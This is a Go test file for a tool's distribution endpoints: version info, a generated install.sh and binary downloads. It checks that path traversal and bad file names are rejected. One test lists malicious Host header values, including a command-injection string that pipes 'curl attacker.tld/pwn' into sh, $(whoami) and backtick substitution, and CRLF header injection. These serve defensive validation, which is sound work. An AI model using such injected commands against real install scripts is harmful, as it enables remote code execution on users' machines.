package main

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/go-chi/chi/v5"
	"github.com/sdd-harness/sdd-harness/internal/api"
	"github.com/sdd-harness/sdd-harness/internal/store"
)

func TestDistributionRoutesVersionInstallAndDownloads(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "ctx-darwin-arm64"), []byte("fake-binary"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "checksums.txt"), []byte(strings.Repeat("a", 64)+"  ctx-darwin-arm64\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	r := chi.NewRouter()
	registerDistributionRoutes(r, dir)

	// 1. /api/v1/version
	rec := httptest.NewRecorder()
	r.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/api/v1/version", nil))
	if rec.Code != http.StatusOK {
		t.Fatalf("/api/v1/version status=%d", rec.Code)
	}
	var ver struct {
		Version            string   `json:"version"`
		DownloadsAvailable bool     `json:"downloads_available"`
		Platforms          []string `json:"platforms"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &ver); err != nil {
		t.Fatalf("decode version: %v", err)
	}
	if !ver.DownloadsAvailable || len(ver.Platforms) != 1 || ver.Platforms[0] != "darwin-arm64" {
		t.Fatalf("unexpected version response: %+v", ver)
	}

	// 2. /install.sh
	rec = httptest.NewRecorder()
	req := httptest.NewRequest(http.MethodGet, "http://ctx.team.internal/install.sh", nil)
	r.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "ctx.team.internal") {
		t.Fatalf("/install.sh failed: status=%d body=%s", rec.Code, rec.Body.String())
	}

	// 3. Valid /downloads/ctx-darwin-arm64
	rec = httptest.NewRecorder()
	r.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/downloads/ctx-darwin-arm64", nil))
	if rec.Code != http.StatusOK || rec.Body.String() != "fake-binary" {
		t.Fatalf("/downloads/ctx-darwin-arm64 status=%d body=%q", rec.Code, rec.Body.String())
	}

	// 4. Path traversal / invalid name rejected
	for _, bad := range []string{"/downloads/..%2Fsecret", "/downloads/evil.sh"} {
		rec = httptest.NewRecorder()
		r.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, bad, nil))
		if rec.Code != http.StatusBadRequest && rec.Code != http.StatusNotFound {
			t.Fatalf("expected 400/404 for %s, got %d", bad, rec.Code)
		}
	}
}

func TestInstallShRejectsInvalidHostHeadersAndAllowsValidHosts(t *testing.T) {
	r := chi.NewRouter()
	registerDistributionRoutes(r, t.TempDir())

	badHosts := []string{
		"",
		`evil.local"; curl attacker.tld/pwn | sh; #`,
		`$(whoami).example.com`,
		"host`id`.local",
		"host.local\r\nX-Injected: 1",
		"host.local/path",
		"user@host.local",
		"host.local:99999",
		"host.local:abc",
		"host.local:",
		"[::1]:",
		"host with spaces",
		"[::1",
		"host.local?a=b",
		"host.local#frag",
	}
	for _, h := range badHosts {
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(http.MethodGet, "http://example.com/install.sh", nil)
		req.Host = h
		r.ServeHTTP(rec, req)
		if rec.Code != http.StatusBadRequest {
			t.Fatalf("expected 400 for malicious Host %q, got status=%d body=%q", h, rec.Code, rec.Body.String())
		}
	}

	goodHosts := []string{
		"ctx.team.internal",
		"hub.internal:8080",
		"127.0.0.1:8799",
		"[::1]:8799",
		"localhost",
	}
	for _, h := range goodHosts {
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(http.MethodGet, "http://example.com/install.sh", nil)
		req.Host = h
		r.ServeHTTP(rec, req)
		if rec.Code != http.StatusOK {
			t.Fatalf("expected 200 for valid Host %q, got status=%d body=%q", h, rec.Code, rec.Body.String())
		}
		wantOrigin := `ORIGIN="${CTX_INSTALL_ORIGIN:-http://` + h + `}"`
		if !strings.Contains(rec.Body.String(), wantOrigin) {
			t.Fatalf("expected %q in install script for Host %q, got:\n%s", wantOrigin, h, rec.Body.String())
		}
	}
}

func TestDownloadsAllowWindowsExeArtifacts(t *testing.T) {
	dir := t.TempDir()
	allowed := []string{
		"ctx-windows-amd64.exe",
		"ctx-windows-arm64.exe",
		"ctx-serve-windows-amd64.exe",
	}
	for _, name := range allowed {
		if err := os.WriteFile(filepath.Join(dir, name), []byte("pe-"+name), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	disallowed := []string{
		"ctx-windows-386.exe",
		"ctx-serve-windows-arm64.exe",
		"ctx-windows-amd64.exe.bak",
	}
	for _, name := range disallowed {
		if err := os.WriteFile(filepath.Join(dir, name), []byte("bad"), 0o644); err != nil {
			t.Fatal(err)
		}
	}

	r := chi.NewRouter()
	registerDistributionRoutes(r, dir)

	for _, name := range allowed {
		rec := httptest.NewRecorder()
		r.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/downloads/"+name, nil))
		if rec.Code != http.StatusOK || rec.Body.String() != "pe-"+name {
			t.Fatalf("expected 200 for %s, got status=%d body=%q", name, rec.Code, rec.Body.String())
		}
		if ct := rec.Header().Get("Content-Type"); ct != "application/octet-stream" {
			t.Fatalf("expected application/octet-stream for %s, got %q", name, ct)
		}
	}

	for _, name := range disallowed {
		rec := httptest.NewRecorder()
		r.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/downloads/"+name, nil))
		if rec.Code != http.StatusBadRequest {
			t.Fatalf("expected 400 for disallowed %s, got %d", name, rec.Code)
		}
	}
}

func TestSDD101Wave2_DistributionRoutesNotShadowedByUnifiedURLs(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "ctx-darwin-arm64"), []byte("bin-payload"), 0o755); err != nil {
		t.Fatal(err)
	}
	r, _ := api.NewRouter(api.Dependencies{Repo: store.NewMemoryStore()})
	registerDistributionRoutes(r, dir)

	recInstall := httptest.NewRecorder()
	r.ServeHTTP(recInstall, httptest.NewRequest(http.MethodGet, "http://ctx.team.internal/install.sh", nil))
	if recInstall.Code != http.StatusOK || !strings.Contains(recInstall.Body.String(), "ctx.team.internal") {
		t.Fatalf("/install.sh shadowed: status=%d body=%q", recInstall.Code, recInstall.Body.String())
	}

	recDL := httptest.NewRecorder()
	r.ServeHTTP(recDL, httptest.NewRequest(http.MethodGet, "/downloads/ctx-darwin-arm64", nil))
	if recDL.Code != http.StatusOK || recDL.Body.String() != "bin-payload" {
		t.Fatalf("/downloads/ctx-darwin-arm64 shadowed: status=%d body=%q", recDL.Code, recDL.Body.String())
	}
}
